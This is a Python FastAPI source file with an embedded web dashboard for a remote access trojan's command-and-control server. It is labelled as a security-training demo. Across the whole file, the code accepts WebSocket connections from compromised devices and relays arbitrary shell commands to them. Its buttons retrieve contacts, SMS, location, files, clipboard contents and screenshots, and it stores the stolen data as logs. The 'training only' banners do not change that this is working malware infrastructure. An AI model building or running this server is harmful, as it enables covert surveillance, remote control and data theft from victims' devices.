from fastapi import FastAPI, WebSocket, WebSocketDisconnect, HTTPException
from fastapi.middleware.cors import CORSMiddleware
from fastapi.responses import HTMLResponse
from pydantic import BaseModel
from typing import List, Dict, Any, Optional
import json
import asyncio
from datetime import datetime
import uvicorn

app = FastAPI(title="Demo RAT C2 Panel - Security Training")

app.add_middleware(
    CORSMiddleware,
    allow_origins=["*"],
    allow_credentials=True,
    allow_methods=["*"],
    allow_headers=["*"],
)

# ==================== MA'LUMOTLAR MODELLARI ====================
class CommandModel(BaseModel):
    type: str
    number: Optional[str] = None
    message: Optional[str] = None
    package_name: Optional[str] = None
    path: Optional[str] = None
    text: Optional[str] = None
    command: Optional[str] = None

class LogModel(BaseModel):
    device_id: str
    logs: List[Dict[str, Any]]

# ==================== CONNECTION MANAGER ====================
class ConnectionManager:
    def __init__(self):
        self.active_connections: Dict[str, WebSocket] = {}
        self.devices: Dict[str, Dict] = {}
        self.logs: Dict[str, List] = {}
        self.responses: Dict[str, List] = {}
    
    async def connect(self, websocket: WebSocket, device_id: str):
        await websocket.accept()
        self.active_connections[device_id] = websocket
        self.devices[device_id] = {
            "device_id": device_id,
            "connected_at": datetime.now().isoformat(),
            "last_seen": datetime.now().isoformat(),
            "status": "online"
        }
        if device_id not in self.responses:
            self.responses[device_id] = []
        print(f"✅ {device_id} ulandi | Jami: {len(self.active_connections)}")
    
    def disconnect(self, device_id: str):
        if device_id in self.active_connections:
            del self.active_connections[device_id]
        if device_id in self.devices:
            self.devices[device_id]["status"] = "offline"
            self.devices[device_id]["last_seen"] = datetime.now().isoformat()
        print(f"❌ {device_id} uzildi | Qolgan: {len(self.active_connections)}")
    
    async def send_command(self, device_id: str, command: Dict) -> bool:
        if device_id in self.active_connections:
            try:
                await self.active_connections[device_id].send_text(json.dumps(command))
                return True
            except Exception as e:
                print(f"⚠️ {device_id} ga komanda yuborilmadi: {e}")
                return False
        return False
    
    def add_log(self, device_id: str, log: Dict):
        if device_id not in self.logs:
            self.logs[device_id] = []
        self.logs[device_id].append({
            **log,
            "received_at": datetime.now().isoformat()
        })
        # Faqat oxirgi 500 ta log saqlash
        if len(self.logs[device_id]) > 500:
            self.logs[device_id] = self.logs[device_id][-500:]
    
    def add_response(self, device_id: str, response: Dict):
        if device_id not in self.responses:
            self.responses[device_id] = []
        self.responses[device_id].append({
            **response,
            "received_at": datetime.now().isoformat()
        })
        if len(self.responses[device_id]) > 200:
            self.responses[device_id] = self.responses[device_id][-200:]

manager = ConnectionManager()

# ==================== REST API ENDPOINTS ====================

@app.get("/")
async def root():
    return {
        "message": "Demo RAT C2 Panel - Security Training",
        "version": "1.0.0",
        "online_devices": len(manager.active_connections),
        "total_devices": len(manager.devices),
        "devices_list": list(manager.active_connections.keys())
    }

@app.get("/devices")
async def get_devices():
    """Barcha qurilmalar ro'yxati"""
    return list(manager.devices.values())

@app.get("/devices/{device_id}")
async def get_device(device_id: str):
    """Bitta qurilma ma'lumoti"""
    if device_id not in manager.devices:
        raise HTTPException(status_code=404, detail="Device not found")
    return manager.devices[device_id]

@app.get("/devices/{device_id}/logs")
async def get_logs(device_id: str, limit: int = 100):
    """Qurilma loglari"""
    logs = manager.logs.get(device_id, [])
    return {
        "device_id": device_id,
        "total_count": len(logs),
        "count": min(len(logs), limit),
        "logs": logs[-limit:] if logs else []
    }

@app.get("/devices/{device_id}/responses")
async def get_responses(device_id: str, limit: int = 100):
    """Qurilmadan kelgan javoblar"""
    responses = manager.responses.get(device_id, [])
    return {
        "device_id": device_id,
        "total_count": len(responses),
        "count": min(len(responses), limit),
        "responses": responses[-limit:] if responses else []
    }

@app.post("/devices/{device_id}/command")
async def send_command(device_id: str, command: CommandModel):
    """Qurilmaga komanda yuborish"""
    if device_id not in manager.active_connections:
        raise HTTPException(status_code=404, detail="Device not connected")
    
    command_dict = command.dict(exclude_none=True)
    success = await manager.send_command(device_id, command_dict)
    
    if not success:
        raise HTTPException(status_code=500, detail="Failed to send command")
    
    return {
        "status": "sent",
        "device_id": device_id,
        "command": command_dict,
        "timestamp": datetime.now().isoformat()
    }

@app.post("/api/logs")
async def receive_logs(data: LogModel):
    """Qurilmadan loglarni qabul qilish"""
    device_id = data.device_id
    logs = data.logs
    
    for log in logs:
        manager.add_log(device_id, log)
        
        # Agar response bo'lsa, alohida saqlaymiz
        if log.get("type") == "response":
            manager.add_response(device_id, log)
    
    # Qurilma faolligini yangilash
    if device_id in manager.devices:
        manager.devices[device_id]["last_seen"] = datetime.now().isoformat()
    
    print(f"📥 {device_id} dan {len(logs)} ta log qabul qilindi")
    return {"status": "ok", "received": len(logs)}

@app.delete("/devices/{device_id}")
async def delete_device(device_id: str):
    """Qurilma ma'lumotlarini o'chirish"""
    if device_id in manager.active_connections:
        await manager.active_connections[device_id].close()
        del manager.active_connections[device_id]
    
    if device_id in manager.devices:
        del manager.devices[device_id]
    
    if device_id in manager.logs:
        del manager.logs[device_id]
    
    if device_id in manager.responses:
        del manager.responses[device_id]
    
    return {"status": "deleted", "device_id": device_id}

# ==================== WEBSOCKET ENDPOINT ====================

@app.websocket("/ws")
async def websocket_endpoint(websocket: WebSocket):
    device_id = websocket.query_params.get("device_id", "unknown")
    
    # Agar unknown bo'lsa, unique ID yaratamiz
    if device_id == "unknown":
        device_id = f"device_{datetime.now().timestamp()}"
    
    await manager.connect(websocket, device_id)
    
    try:
        while True:
            data = await websocket.receive_text()
            message = json.loads(data)
            
            # Javoblarni qayta ishlash
            if message.get("type") == "response":
                manager.add_response(device_id, message)
                print(f"📨 {device_id} dan javob: {message.get('response_type')}")
            
            # Heartbeat
            elif message.get("type") == "heartbeat":
                manager.devices[device_id]["last_seen"] = datetime.now().isoformat()
                print(f"💓 {device_id} heartbeat")
            
            # Loglar
            elif message.get("type") == "log":
                manager.add_log(device_id, message)
                print(f"📝 {device_id} log: {message.get('log_type', 'unknown')}")
                
    except WebSocketDisconnect:
        manager.disconnect(device_id)
    except Exception as e:
        print(f"⚠️ {device_id} xato: {e}")
        manager.disconnect(device_id)

# ==================== WEB INTERFACE ====================

HTML_PAGE = """
<!DOCTYPE html>
<html>
<head>
    <meta charset="UTF-8">
    <title>Demo RAT C2 Panel - Security Training</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body { 
            font-family: 'Courier New', monospace; 
            background: #0a0e1a; 
            color: #00ffaa; 
            padding: 20px;
        }
        .container { max-width: 1600px; margin: 0 auto; }
        
        /* Header */
        h1 { 
            color: #00ffaa; 
            border-bottom: 2px solid #00ffaa; 
            padding-bottom: 10px; 
            margin-bottom: 20px;
            font-size: 24px;
        }
        .status-bar {
            background: #0d1117;
            padding: 12px;
            border-radius: 8px;
            margin-bottom: 20px;
            border: 1px solid #00ffaa30;
            display: flex;
            justify-content: space-between;
            align-items: center;
        }
        .online { color: #00ffaa; font-weight: bold; }
        .offline { color: #ff4444; }
        
        /* Layout */
        .main-grid {
            display: grid;
            grid-template-columns: 300px 1fr;
            gap: 20px;
        }
        
        /* Device List */
        .device-list {
            background: #0d1117;
            border-radius: 8px;
            border: 1px solid #00ffaa30;
            overflow: hidden;
        }
        .device-header {
            background: #00ffaa20;
            padding: 12px;
            font-weight: bold;
            border-bottom: 1px solid #00ffaa30;
        }
        .device-card {
            padding: 12px;
            border-bottom: 1px solid #00ffaa10;
            cursor: pointer;
            transition: all 0.2s;
        }
        .device-card:hover {
            background: #00ffaa10;
        }
        .device-card.selected {
            background: #00ffaa20;
            border-left: 3px solid #00ffaa;
        }
        .device-name {
            font-weight: bold;
            font-size: 12px;
            word-break: break-all;
        }
        .device-status {
            font-size: 10px;
            margin-top: 5px;
        }
        
        /* Control Panel */
        .control-panel {
            background: #0d1117;
            border-radius: 8px;
            border: 1px solid #00ffaa30;
            overflow: hidden;
        }
        .panel-header {
            background: #00ffaa20;
            padding: 12px;
            font-weight: bold;
            border-bottom: 1px solid #00ffaa30;
        }
        .panel-content {
            padding: 15px;
        }
        
        /* Command Buttons */
        .command-buttons {
            display: flex;
            flex-wrap: wrap;
            gap: 8px;
            margin-bottom: 15px;
            padding-bottom: 15px;
            border-bottom: 1px solid #00ffaa20;
        }
        .cmd-btn {
            background: #1a2332;
            color: #00ffaa;
            border: 1px solid #00ffaa;
            padding: 6px 12px;
            border-radius: 4px;
            cursor: pointer;
            font-size: 12px;
            font-family: monospace;
            transition: all 0.2s;
        }
        .cmd-btn:hover {
            background: #00ffaa;
            color: #0d1117;
        }
        
        /* Terminal */
        .terminal {
            background: #000000;
            border-radius: 6px;
            padding: 12px;
            margin-bottom: 15px;
        }
        .terminal-input {
            display: flex;
            gap: 8px;
        }
        .terminal-input input {
            flex: 1;
            background: #0d1117;
            border: 1px solid #00ffaa;
            color: #00ffaa;
            padding: 10px;
            font-family: monospace;
            border-radius: 4px;
        }
        .terminal-input input:focus {
            outline: none;
            box-shadow: 0 0 5px #00ffaa;
        }
        .terminal-output {
            background: #0a0e1a;
            padding: 10px;
            margin-top: 10px;
            border-radius: 4px;
            max-height: 300px;
            overflow-y: auto;
            font-size: 11px;
        }
        .terminal-output pre {
            margin: 0;
            white-space: pre-wrap;
            word-break: break-all;
        }
        
        /* Log Viewer */
        .log-viewer {
            background: #0d1117;
            border-radius: 8px;
            border: 1px solid #00ffaa30;
            margin-top: 20px;
        }
        .log-header {
            background: #00ffaa20;
            padding: 12px;
            font-weight: bold;
            border-bottom: 1px solid #00ffaa30;
        }
        .log-content {
            padding: 12px;
            max-height: 300px;
            overflow-y: auto;
            font-size: 11px;
        }
        .log-entry {
            border-left: 2px solid #00ffaa;
            padding-left: 10px;
            margin: 5px 0;
            font-family: monospace;
        }
        .log-time {
            color: #00ffaa80;
        }
        
        /* Info */
        .info-bar {
            margin-top: 20px;
            padding: 10px;
            background: #00ffaa10;
            border-radius: 6px;
            text-align: center;
            font-size: 11px;
        }
    </style>
</head>
<body>
<div class="container">
    <h1>🎯 DEMO RAT C2 PANEL - Security Training Only</h1>
    
    <div class="status-bar" id="statusBar">
        <span>📡 <span id="onlineCount">0</span> devices online</span>
        <span>💾 <span id="totalCount">0</span> total devices</span>
        <span>⚡ WebSocket Ready</span>
    </div>
    
    <div class="main-grid">
        <!-- Device List -->
        <div class="device-list">
            <div class="device-header">📱 CONNECTED DEVICES</div>
            <div id="deviceList" style="max-height: 500px; overflow-y: auto;">
                <div style="padding: 20px; text-align: center; color: #666;">Loading...</div>
            </div>
        </div>
        
        <!-- Control Panel -->
        <div>
            <div class="control-panel" id="controlPanel" style="display: none;">
                <div class="panel-header">🎮 COMMAND CENTER | <span id="selectedDevice">No device</span></div>
                <div class="panel-content">
                    <div class="command-buttons" id="commandButtons"></div>
                    
                    <div class="terminal">
                        <div class="terminal-input">
                            <input type="text" id="commandInput" placeholder="Type command or use buttons above...">
                        </div>
                        <div class="terminal-output">
                            <pre id="output">> Select a device from the list to begin</pre>
                        </div>
                    </div>
                </div>
            </div>
            
            <div class="log-viewer">
                <div class="log-header">📋 REAL-TIME LOGS</div>
                <div class="log-content" id="logContent">
                    <div>Select a device to view logs</div>
                </div>
            </div>
        </div>
    </div>
    
    <div class="info-bar">
        ⚠️ FOR SECURITY TRAINING AND LABORATORY USE ONLY ⚠️
    </div>
</div>

<script>
    let currentDevice = null;
    let refreshInterval = null;
    
    // Load devices list
    async function loadDevices() {
        try {
            const res = await fetch('/devices');
            const devices = await res.json();
            
            const onlineCount = devices.filter(d => d.status === 'online').length;
            document.getElementById('onlineCount').innerHTML = onlineCount;
            document.getElementById('totalCount').innerHTML = devices.length;
            
            const container = document.getElementById('deviceList');
            if (devices.length === 0) {
                container.innerHTML = '<div style="padding: 20px; text-align: center; color: #666;">No devices connected</div>';
                document.getElementById('controlPanel').style.display = 'none';
                return;
            }
            
            container.innerHTML = devices.map(d => `
                <div class="device-card ${currentDevice === d.device_id ? 'selected' : ''}" onclick="selectDevice('${d.device_id.replace(/'/g, "\\'")}')">
                    <div class="device-name">📱 ${d.device_id.substring(0, 30)}${d.device_id.length > 30 ? '...' : ''}</div>
                    <div class="device-status">
                        Status: <span class="${d.status}">${d.status}</span>
                    </div>
                    <div class="device-status">Last: ${new Date(d.last_seen).toLocaleTimeString()}</div>
                </div>
            `).join('');
            
            if (currentDevice) {
                document.getElementById('controlPanel').style.display = 'block';
                document.getElementById('selectedDevice').innerHTML = currentDevice.substring(0, 40);
                await loadLogs();
            }
        } catch(e) {
            console.error('Error loading devices:', e);
        }
    }
    
    // Select device
    async function selectDevice(deviceId) {
        currentDevice = deviceId;
        document.getElementById('controlPanel').style.display = 'block';
        document.getElementById('selectedDevice').innerHTML = deviceId.substring(0, 40);
        addOutput(`> Connected to device: ${deviceId}`);
        await loadDevices();
        await loadLogs();
    }
    
    // Send command
    async function sendCommand(type, data = {}) {
        if (!currentDevice) {
            addOutput('> ERROR: No device selected');
            return;
        }
        
        const command = { type, ...data };
        addOutput(`> Sending: ${type}`);
        
        try {
            const res = await fetch(`/devices/${encodeURIComponent(currentDevice)}/command`, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify(command)
            });
            
            if (res.ok) {
                addOutput(`✓ Command sent: ${type}`);
            } else {
                addOutput(`✗ Failed to send command: ${res.status}`);
            }
        } catch(e) {
            addOutput(`✗ Error: ${e.message}`);
        }
    }
    
    // Add output to terminal
    function addOutput(text) {
        const output = document.getElementById('output');
        const timestamp = new Date().toLocaleTimeString();
        output.innerHTML += `[${timestamp}] ${text}\\n`;
        output.scrollTop = output.scrollHeight;
    }
    
    // Load logs
    async function loadLogs() {
        if (!currentDevice) return;
        
        try {
            const res = await fetch(`/devices/${encodeURIComponent(currentDevice)}/responses?limit=30`);
            const data = await res.json();
            
            const logDiv = document.getElementById('logContent');
            if (data.responses && data.responses.length > 0) {
                logDiv.innerHTML = data.responses.map(log => {
                    const time = new Date(log.received_at || log.timestamp).toLocaleTimeString();
                    const type = log.response_type || log.type || 'unknown';
                    const info = JSON.stringify(log.data || {}).substring(0, 150);
                    return `<div class="log-entry">
                        <span class="log-time">[${time}]</span> 
                        <strong>${type}</strong>: ${info}
                    </div>`;
                }).join('');
            } else {
                logDiv.innerHTML = '<div>No responses yet. Send a command to see results...</div>';
            }
        } catch(e) {
            console.error('Error loading logs:', e);
        }
    }
    
    // Handle terminal input
    document.addEventListener('DOMContentLoaded', () => {
        const input = document.getElementById('commandInput');
        if (input) {
            input.addEventListener('keypress', async (e) => {
                if (e.key === 'Enter') {
                    const val = input.value.trim();
                    if (val) {
                        await sendCommand('exec_command', { command: val });
                        input.value = '';
                    }
                }
            });
        }
    });
    
    // Quick commands
    const quickCommands = [
        { label: '📱 Device Info', type: 'get_device_info' },
        { label: '📸 Screenshot', type: 'get_screenshot' },
        { label: '📞 Contacts', type: 'get_contacts' },
        { label: '💬 SMS', type: 'get_sms' },
        { label: '📍 Location', type: 'get_location' },
        { label: '📁 Files', type: 'get_files' },
        { label: '📋 Clipboard', type: 'get_clipboard' },
        { label: '🔔 Toast', type: 'show_toast', data: { message: 'Demo Message' } },
        { label: '📊 System Info', type: 'get_device_info' }
    ];
    
    function loadCommandButtons() {
        const container = document.getElementById('commandButtons');
        if (container) {
            container.innerHTML = quickCommands.map(cmd => `
                <button class="cmd-btn" onclick="sendCommand('${cmd.type}', ${JSON.stringify(cmd.data || {})})">
                    ${cmd.label}
                </button>
            `).join('');
        }
    }
    
    // Auto refresh
    setInterval(() => {
        loadDevices();
        if (currentDevice) loadLogs();
    }, 3000);
    
    loadCommandButtons();
    loadDevices();
</script>
</body>
</html>
"""

@app.get("/panel")
async def panel():
    """Web control panel"""
    return HTMLResponse(HTML_PAGE)

# ==================== MAIN ====================
if __name__ == "__main__":
    print("""
    ╔═══════════════════════════════════════════════════════════╗
    ║     DEMO RAT C2 PANEL - Security Training Only           ║
    ╠═══════════════════════════════════════════════════════════╣
    ║  Server: http://localhost:8000                           ║
    ║  Panel:  http://localhost:8000/panel                     ║
    ║  API:    http://localhost:8000/devices                   ║
    ╠═══════════════════════════════════════════════════════════╣
    ║  ⚠️  FOR LABORATORY USE ONLY                             ║
    ║  ⚠️  Do not use on real devices without permission       ║
    ╚═══════════════════════════════════════════════════════════╝
    """)
    uvicorn.run(
        app, 
        host="0.0.0.0", 
        port=8000,
        log_level="info"
    )
